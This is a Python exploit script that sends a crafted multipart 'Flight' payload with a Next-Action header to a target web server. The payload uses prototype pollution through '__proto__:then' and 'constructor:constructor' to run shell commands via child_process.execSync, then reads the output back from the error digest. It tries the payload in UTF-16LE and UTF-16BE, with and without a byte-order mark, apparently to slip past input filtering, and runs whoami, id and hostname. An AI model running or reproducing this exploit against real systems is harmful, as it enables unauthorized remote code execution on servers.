#!/usr/bin/env python3
"""
UTF-16BE investigation — why does the output look garbled?

Tests UTF-16BE vs UTF-16LE side by side with multiple commands
to understand the decoding path difference.
"""

import sys, json, uuid, re, warnings
import requests

warnings.filterwarnings("ignore")

TARGET = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://localhost"

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"


def _flight_fields(cmd: str) -> dict:
    safe = cmd.replace("\\", "\\\\").replace("'", "\\'")
    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{safe}',{{timeout:5000}}).toString().trim();"
        f"throw Object.assign(new Error('NEXT_REDIRECT'),{{digest:`${{res}}`}});"
    )
    field_0 = json.dumps({
        "then":   "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value":  '{"then": "$B0"}',
        "_response": {
            "_prefix":   prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })
    return {"0": field_0, "1": '"$@0"'}


def _build_encoded_body(fields: dict, charset: str, encoding: str) -> tuple:
    boundary = uuid.uuid4().hex
    parts = b""
    for name, value in fields.items():
        parts += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n'
            f"Content-Type: text/plain; charset={charset}\r\n\r\n"
        ).encode("ascii")
        parts += value.encode(encoding)
        parts += b"\r\n"
    parts += f"--{boundary}--\r\n".encode("ascii")
    return parts, f"multipart/form-data; boundary={boundary}"


def send_attack(cmd: str, charset: str, encoding: str):
    fields = _flight_fields(cmd)
    body, ct = _build_encoded_body(fields, charset, encoding)
    r = requests.post(
        f"{TARGET}/",
        data=body,
        headers={"Next-Action": "x", "Content-Type": ct},
        verify=False,
        timeout=10,
    )
    return r


def show_raw_body(r, label_text: str):
    print(f"  {BOLD}{label_text}{RESET}")
    print(f"  {DIM}HTTP {r.status_code}  ({len(r.content)} bytes){RESET}")
    # Show raw bytes of body
    raw = r.content
    print(f"  {DIM}Raw hex (first 200 bytes):{RESET}")
    for i in range(0, min(len(raw), 200), 32):
        chunk = raw[i:i+32]
        hex_str = " ".join(f"{b:02x}" for b in chunk)
        ascii_str = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        print(f"    {DIM}{i:04x}: {hex_str:<72} {ascii_str}{RESET}")
    print(f"  {DIM}Body as text:{RESET}")
    for line in r.text.splitlines():
        print(f"    {DIM}{line}{RESET}")
    # Try to extract digest
    m = re.search(r'"digest"\s*:\s*"([^"]*)"', r.text)
    if m:
        print(f"  {GREEN}Digest: {CYAN}{m.group(1)!r}{RESET}")
    else:
        print(f"  {YELLOW}No digest found{RESET}")
    print()


# ── Compare byte representations ─────────────────────────────────────────────

print(f"\n{BOLD}{BLUE}UTF-16BE Investigation{RESET}\n")

# Show encoding differences
test_str = "__proto__"
print(f"{BOLD}Byte comparison for {test_str!r}:{RESET}")
for enc_name, enc in [("UTF-16LE", "utf-16-le"), ("UTF-16BE", "utf-16-be")]:
    encoded = test_str.encode(enc)
    hex_str = " ".join(f"{b:02x}" for b in encoded)
    print(f"  {enc_name}: {hex_str}")
print()

# Show encoding differences for the full prefix
test_prefix = "process.mainModule"
print(f"{BOLD}Byte comparison for {test_prefix!r}:{RESET}")
for enc_name, enc in [("UTF-16LE", "utf-16-le"), ("UTF-16BE", "utf-16-be")]:
    encoded = test_prefix.encode(enc)
    hex_str = " ".join(f"{b:02x}" for b in encoded)
    print(f"  {enc_name}: {hex_str}")
print()

# ── Test 1: Simple commands, both encodings ──────────────────────────────────

COMMANDS = ["whoami", "echo hello", "id", "hostname", "pwd"]

for cmd in COMMANDS:
    print(f"{BOLD}{'─' * 70}{RESET}")
    print(f"{BOLD}Command: {cmd!r}{RESET}\n")

    for charset, encoding in [("UTF-16LE", "utf-16-le"), ("UTF-16BE", "utf-16-be")]:
        try:
            r = send_attack(cmd, charset, encoding)
            show_raw_body(r, f"{charset} response:")
        except Exception as e:
            print(f"  {RED}ERR ({charset}): {e}{RESET}\n")

print(f"{BOLD}{'─' * 70}{RESET}")

# ── Test 2: Check if UTF-16BE with BOM works differently ────────────────────

print(f"\n{BOLD}Extra test: UTF-16BE with explicit BOM prefix{RESET}\n")

fields = _flight_fields("whoami")
boundary = uuid.uuid4().hex
parts = b""
for name, value in fields.items():
    parts += (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{name}"\r\n'
        f"Content-Type: text/plain; charset=UTF-16BE\r\n\r\n"
    ).encode("ascii")
    # Add BOM (FE FF) before the UTF-16BE content
    parts += b"\xfe\xff" + value.encode("utf-16-be")
    parts += b"\r\n"
parts += f"--{boundary}--\r\n".encode("ascii")
ct = f"multipart/form-data; boundary={boundary}"

try:
    r = requests.post(
        f"{TARGET}/",
        data=parts,
        headers={"Next-Action": "x", "Content-Type": ct},
        verify=False,
        timeout=10,
    )
    show_raw_body(r, "UTF-16BE with BOM:")
except Exception as e:
    print(f"  {RED}ERR: {e}{RESET}")
